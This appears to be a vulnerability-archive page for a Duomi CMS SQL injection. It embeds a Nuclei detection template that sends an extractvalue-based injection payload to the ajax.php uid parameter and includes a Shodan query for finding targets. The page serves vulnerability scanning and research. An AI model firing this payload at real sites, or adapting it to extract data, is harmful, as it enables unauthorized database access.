---
title: 'duomicms-sql-injection: Duomi CMS - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Duomi CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/duomicms-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/bL74ViyIN8FUgFNZLDtJIfH35fptFVc7Qlx3L58ERN_CJac2jqdjZO2fECkeWayO7FZQXSXV08Jxn_k1kCy_vA
references:
- https://beaglesecurity.com/blog/vulnerability/duomicms-sql-injection.html
- https://nvd.nist.gov/vuln/detail/CVE-2018-18084
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/DuomiCms-SQLi-(CNVD-2018-05568).json
- https://zhuanlan.zhihu.com/p/31247604
- https://blog.csdn.net/RestoreJustice/article/details/129735200
- https://cn-sec.com/archives/76662.html
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/duomicms-sql-injection.yaml
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
---

# duomicms-sql-injection: Duomi CMS - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bL74ViyIN8FUgFNZLDtJIfH35fptFVc7Qlx3L58ERN_CJac2jqdjZO2fECkeWayO7FZQXSXV08Jxn_k1kCy_vA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Duomi CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Duomi CMS contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: duomicms-sql-injection

info:
  name: Duomi CMS - SQL Injection
  author: pikpikcu
  severity: critical
  description: Duomi CMS contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://redn3ck.github.io/2016/11/01/duomiCMS/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"DuomiCMS"
  tags: duomicms,sqli,vuln
variables:
  num: "999999999"

http:
  - method: GET
    path:
      - "{{BaseURL}}/duomiphp/ajax.php?action=addfav&id=1&uid=1%20and%20extractvalue(1,concat_ws(1,1,md5({{num}})))"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '{{md5({{num}})}}'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100afab240385af02c940e4f8c4b2db3f95c566cada6afda73486d00167bcadec3a02200d6b87507530fd1191d639b5ab795ce5ab8e39db547846d53418441e19161a7a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_duomicms-sql-injection-duomi-cms-sql-injection.yaml`](../../pocs/2025/2025_duomicms-sql-injection-duomi-cms-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/duomicms-sql-injection.yaml
- https://beaglesecurity.com/blog/vulnerability/duomicms-sql-injection.html
- https://nvd.nist.gov/vuln/detail/CVE-2018-18084
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/DuomiCms-SQLi-(CNVD-2018-05568).json
- https://zhuanlan.zhihu.com/p/31247604
- https://blog.csdn.net/RestoreJustice/article/details/129735200
- https://cn-sec.com/archives/76662.html
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/duomicms-sql-injection.yaml
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
